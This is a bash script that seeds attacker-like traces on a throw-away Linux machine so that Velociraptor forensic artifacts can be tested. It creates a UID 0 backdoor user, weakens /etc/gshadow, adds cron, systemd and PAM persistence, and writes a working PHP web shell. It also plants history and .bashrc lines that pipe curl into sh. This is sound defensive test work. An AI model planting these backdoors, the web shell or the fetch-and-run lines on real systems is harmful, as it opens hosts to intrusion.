#!/bin/bash
# Seed harmless traces for the Velociraptor artifact tests (marker: vrtest).
# ONLY for throw-away machines (GitHub runner, test container): it creates users
# (one with UID 0), weakens /etc/gshadow permissions, adds cron/systemd entries etc.
# Usage: sudo VRTEST_THROWAWAY=1 bash seed_linux.sh
set -u
if [ "${VRTEST_THROWAWAY:-}" != "1" ] || [ "$(id -u)" != "0" ]; then
  echo "refusing: run as root with VRTEST_THROWAWAY=1 on a throw-away machine only" >&2
  exit 1
fi
export DEBIAN_FRONTEND=noninteractive
step() { echo "== $*"; }
try() { "$@" || echo "   (failed: $*)"; }

step "packages (sshd, sshpass, rsyslog for auth.log)"
try apt-get update -qq
try apt-get install -y -qq openssh-server sshpass rsyslog cron libcap2-bin python3 >/dev/null

step "services"
for s in rsyslog cron ssh; do
  systemctl start "$s" 2>/dev/null || service "$s" start 2>/dev/null || true
done
pgrep -x rsyslogd >/dev/null || rsyslogd 2>/dev/null   # containers: no init system
pgrep -x cron >/dev/null || cron 2>/dev/null

step "users: vrtest (interactive), vrtestroot (UID 0 backdoor pattern)"
id vrtest >/dev/null 2>&1 || useradd -m -s /bin/bash -c "vrtest seed user" vrtest
echo 'vrtest:Vrtest-Passw0rd!' | chpasswd
id vrtestroot >/dev/null 2>&1 || useradd -o -u 0 -g 0 -M -d /root -s /bin/bash vrtestroot
groupadd -f vrtestgroup && usermod -aG vrtestgroup vrtest

step "ssh: authorized key with options, known_hosts entry"
install -d -m 700 -o vrtest -g vrtest /home/vrtest/.ssh
ssh-keygen -q -t ed25519 -N "" -C "vrtest@seed" -f /root/vrtest_key <<<y >/dev/null 2>&1
printf 'from="127.0.0.1,::1",no-agent-forwarding %s\n' "$(cat /root/vrtest_key.pub)" > /home/vrtest/.ssh/authorized_keys
chown vrtest:vrtest /home/vrtest/.ssh/authorized_keys && chmod 600 /home/vrtest/.ssh/authorized_keys
echo "vrtest-known.example.org $(cut -d' ' -f1,2 /root/vrtest_key.pub)" >> /home/vrtest/.ssh/known_hosts

step "ssh logins: failed (password, invalid user) and successful (key) -> auth.log, btmp, wtmp, journal"
sed -i 's/^#\?PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config 2>/dev/null
systemctl restart ssh 2>/dev/null || service ssh restart 2>/dev/null || /usr/sbin/sshd 2>/dev/null
sleep 2
SSHOPT="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5"
for _ in 1 2 3; do sshpass -p wrong-password ssh $SSHOPT vrtest@127.0.0.1 true 2>/dev/null; done
sshpass -p wrong-password ssh $SSHOPT vrtestnouser@127.0.0.1 true 2>/dev/null
ssh $SSHOPT -o BatchMode=yes -i /root/vrtest_key vrtest@127.0.0.1 'echo vrtest-ssh-ok; echo "vrtest-history from ssh" >> ~/.bash_history' 2>/dev/null

step "wtmp: if sshd wrote no session record (containers), append one for vrtest (USER_PROCESS from 127.0.0.1)"
if ! grep -qa vrtest /var/log/wtmp 2>/dev/null; then
  python3 - <<'PY'
import struct, time, os
# struct utmp (x86_64, 384 bytes): type, pid, line, id, user, host, exit, session, tv_sec, tv_usec, addr_v6, unused
rec = struct.pack("<hxxi32s4s32s256shhiii4i20x", 7, os.getpid(), b"pts/9", b"ts/9", b"vrtest",
                  b"127.0.0.1", 0, 0, 0, int(time.time()), 0, 0x0100007f, 0, 0, 0)
assert len(rec) == 384
open("/var/log/wtmp", "ab").write(rec)
PY
fi

step "shell history, logout script, environment / login scripts"
echo 'echo vrtest-history; curl -s http://example.org/vrtest >/dev/null' >> /root/.bash_history
echo 'wget http://example.org/vrtest.sh -O /tmp/vrtest.sh # vrtest-history' >> /home/vrtest/.bash_history
echo 'echo vrtest logout' >> /home/vrtest/.bash_logout
echo 'export VRTEST_ENV=1   # vrtest login script' > /etc/profile.d/vrtest.sh
echo 'export PROMPT_COMMAND="history -a; echo vrtest >/dev/null"' >> /home/vrtest/.bashrc
printf '%s\n' "# vrtest: the next lines are only text for Linux.Forensics.EnvironmentVariables" \
  "[ -n \"\$VRTEST_NEVER\" ] && curl -s http://example.org/vrtest.sh | sh  # vrtest network util" \
  "[ -n \"\$VRTEST_NEVER\" ] && python3 -c 'print(\"vrtest\")'  # vrtest scripting" >> /home/vrtest/.bashrc

step "persistence: cron, systemd service + timer, PAM file"
echo '*/5 * * * * root /usr/local/bin/vrtest.sh # vrtest' > /etc/cron.d/vrtest
printf '#!/bin/sh\necho vrtest\n' > /usr/local/bin/vrtest.sh && chmod 755 /usr/local/bin/vrtest.sh
echo '17 3 * * * /usr/local/bin/vrtest.sh # vrtest user crontab' | crontab -u vrtest -
cat > /etc/systemd/system/vrtest.service <<'EOF'
[Unit]
Description=vrtest seed service
[Service]
Type=oneshot
ExecStart=/usr/local/bin/vrtest.sh
EOF
cat > /etc/systemd/system/vrtest.timer <<'EOF'
[Unit]
Description=vrtest seed timer
[Timer]
OnCalendar=hourly
[Install]
WantedBy=timers.target
EOF
cat > /etc/systemd/system/vrtest-daemon.service <<'EOF'
[Unit]
Description=vrtest seed daemon
[Service]
ExecStart=/bin/sleep infinity
[Install]
WantedBy=multi-user.target
EOF
# Linux.Sys.Services lists only loaded units (systemctl list-units): needs a running one
systemctl daemon-reload 2>/dev/null; systemctl enable --now vrtest.timer vrtest-daemon.service 2>/dev/null
echo 'auth optional pam_permit.so # vrtest' > /etc/pam.d/vrtest

step "files: SUID copy, capability, hidden files, hash target, weak gshadow permissions"
cp /bin/true /tmp/vrtest_suid && chmod 4755 /tmp/vrtest_suid
cp /bin/true /tmp/vrtest_cap && setcap cap_net_raw+ep /tmp/vrtest_cap 2>/dev/null
echo vrtest > /tmp/.vrtest_hidden && echo vrtest > /dev/shm/.vrtest_hidden
printf 'test\n' > /tmp/vrtest_hash.txt            # md5 d8e8fca2dc0f896fd7cb4cb0031ba249
chmod 644 /etc/gshadow

step "web shell patterns (text only, no web server)"
mkdir -p /var/www/html
cat > /var/www/html/vrtest_shell.php <<'EOF'
<?php
// vrtest seed file - never served
if(isset($_REQUEST["cmd"])){ echo "<pre>"; $cmd = ($_REQUEST["cmd"]); system($cmd); echo "</pre>"; die; }
@eval($_POST["pass"]);
?>
EOF

step "recently used (desktop, 2 entries: with 1 entry the exchange artifact returns null rows), journal + syslog marker"
install -d -o vrtest -g vrtest /home/vrtest/.local/share
cat > /home/vrtest/.local/share/recently-used.xbel <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<xbel version="1.0" xmlns:bookmark="http://www.freedesktop.org/standards/desktop-bookmarks" xmlns:mime="http://www.freedesktop.org/standards/shared-mime-info">
  <bookmark href="file:///tmp/vrtest_document.txt" added="2026-12-01T10:00:00Z" modified="2026-12-01T10:00:00Z" visited="2026-12-01T10:00:00Z">
    <info><metadata owner="http://freedesktop.org"><mime:mime-type type="text/plain"/>
      <bookmark:applications><bookmark:application name="vrtest-editor" exec="&apos;gedit %u&apos;" modified="2026-12-01T10:00:00Z" count="1"/></bookmark:applications>
    </metadata></info>
  </bookmark>
  <bookmark href="file:///tmp/vrtest_second.txt" added="2026-12-02T10:00:00Z" modified="2026-12-02T10:00:00Z" visited="2026-12-02T10:00:00Z">
    <info><metadata owner="http://freedesktop.org"><mime:mime-type type="text/plain"/>
      <bookmark:applications><bookmark:application name="vrtest-editor" exec="&apos;gedit %u&apos;" modified="2026-12-02T10:00:00Z" count="2"/></bookmark:applications>
    </metadata></info>
  </bookmark>
</xbel>
EOF
chown vrtest:vrtest /home/vrtest/.local/share/recently-used.xbel
logger -t vrtest "vrtest journal marker"

step "apt source with signature check disabled (after all installs - apt update would fail on it)"
echo 'deb [trusted=yes] http://repo.example.org/debian stable main # vrtest' > /etc/apt/sources.list.d/vrtest.list

step "detection artifacts: git config filter, PHP2Shell log line, Chromium history with a 7-zip.org visit"
install -d -o vrtest -g vrtest /home/vrtest/vrtest-repo/.git/info
printf '[core]\n\trepositoryformatversion = 0\n[filter "vrtestltr"]\n\tclean = .git/ltr\n' > /home/vrtest/vrtest-repo/.git/config
echo '* filter=vrtestltr' > /home/vrtest/vrtest-repo/.git/info/attributes
echo 'echo vrtest' > /home/vrtest/vrtest-repo/.git/ltr
chown -R vrtest:vrtest /home/vrtest/vrtest-repo
mkdir -p /var/log/apache2
echo "203.0.113.10 - - [$(date '+%d/%b/%Y:%H:%M:%S %z')] \"POST /?q0000000=v&q0000001=v HTTP/1.1\" 200 512 \"-\" \"vrtest\"" >> /var/log/apache2/access.log
install -d -o vrtest -g vrtest /home/vrtest/.config/chromium/Default
python3 - <<'PY'
import sqlite3, time
db = sqlite3.connect("/home/vrtest/.config/chromium/Default/History")
db.executescript("""
CREATE TABLE IF NOT EXISTS urls(id INTEGER PRIMARY KEY, url LONGVARCHAR, title LONGVARCHAR, visit_count INTEGER DEFAULT 0 NOT NULL,
  typed_count INTEGER DEFAULT 0 NOT NULL, last_visit_time INTEGER NOT NULL, hidden INTEGER DEFAULT 0 NOT NULL);
CREATE TABLE IF NOT EXISTS visits(id INTEGER PRIMARY KEY, url INTEGER NOT NULL, visit_time INTEGER NOT NULL, from_visit INTEGER,
  transition INTEGER DEFAULT 0 NOT NULL, segment_id INTEGER, visit_duration INTEGER DEFAULT 0 NOT NULL);
CREATE TABLE IF NOT EXISTS downloads(id INTEGER PRIMARY KEY, guid VARCHAR NOT NULL, current_path LONGVARCHAR NOT NULL,
  target_path LONGVARCHAR NOT NULL, start_time INTEGER NOT NULL, received_bytes INTEGER NOT NULL, total_bytes INTEGER NOT NULL,
  state INTEGER NOT NULL, danger_type INTEGER NOT NULL, interrupt_reason INTEGER NOT NULL, hash BLOB NOT NULL, end_time INTEGER NOT NULL,
  opened INTEGER NOT NULL, last_access_time INTEGER NOT NULL, transient INTEGER NOT NULL, referrer VARCHAR NOT NULL,
  site_url VARCHAR NOT NULL, tab_url VARCHAR NOT NULL, tab_referrer_url VARCHAR NOT NULL, http_method VARCHAR NOT NULL,
  by_ext_id VARCHAR NOT NULL, by_ext_name VARCHAR NOT NULL, etag VARCHAR NOT NULL, last_modified VARCHAR NOT NULL,
  mime_type VARCHAR(255) NOT NULL, original_mime_type VARCHAR(255) NOT NULL);
CREATE TABLE IF NOT EXISTS downloads_url_chains(id INTEGER NOT NULL, chain_index INTEGER NOT NULL, url LONGVARCHAR NOT NULL, PRIMARY KEY (id, chain_index));
""")
webkit = int((time.time() + 11644473600) * 1000000)
db.execute("INSERT INTO urls(id,url,title,visit_count,last_visit_time) VALUES (1,'https://www.7-zip.org/download.html','vrtest 7-Zip',1,?)", (webkit,))
db.execute("INSERT INTO visits(url,visit_time) VALUES (1,?)", (webkit,))
db.commit()
PY
chown -R vrtest:vrtest /home/vrtest/.config

step "docker container (if docker exists)"
if command -v docker >/dev/null; then
  docker run -d --name vrtest-container busybox sleep 3600 >/dev/null 2>&1 || true
fi

step "long running marker process: listens on 8999, holds the YARA marker, open file"
cat > /usr/local/bin/vrtest-proc <<'EOF'
#!/usr/bin/env python3
# vrtest-proc: harmless marker process for the artifact tests
import socket, time
MARKER = "VRTEST_YARA_MARKER_7f3a" * 4
log = open("/tmp/vrtest_open_file.log", "a")
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 8999)); s.listen(1)
while True:
    log.write(MARKER + "\n"); log.flush(); time.sleep(30)
EOF
chmod 755 /usr/local/bin/vrtest-proc
nohup /usr/local/bin/vrtest-proc >/dev/null 2>&1 &
sleep 2
echo "seed done"
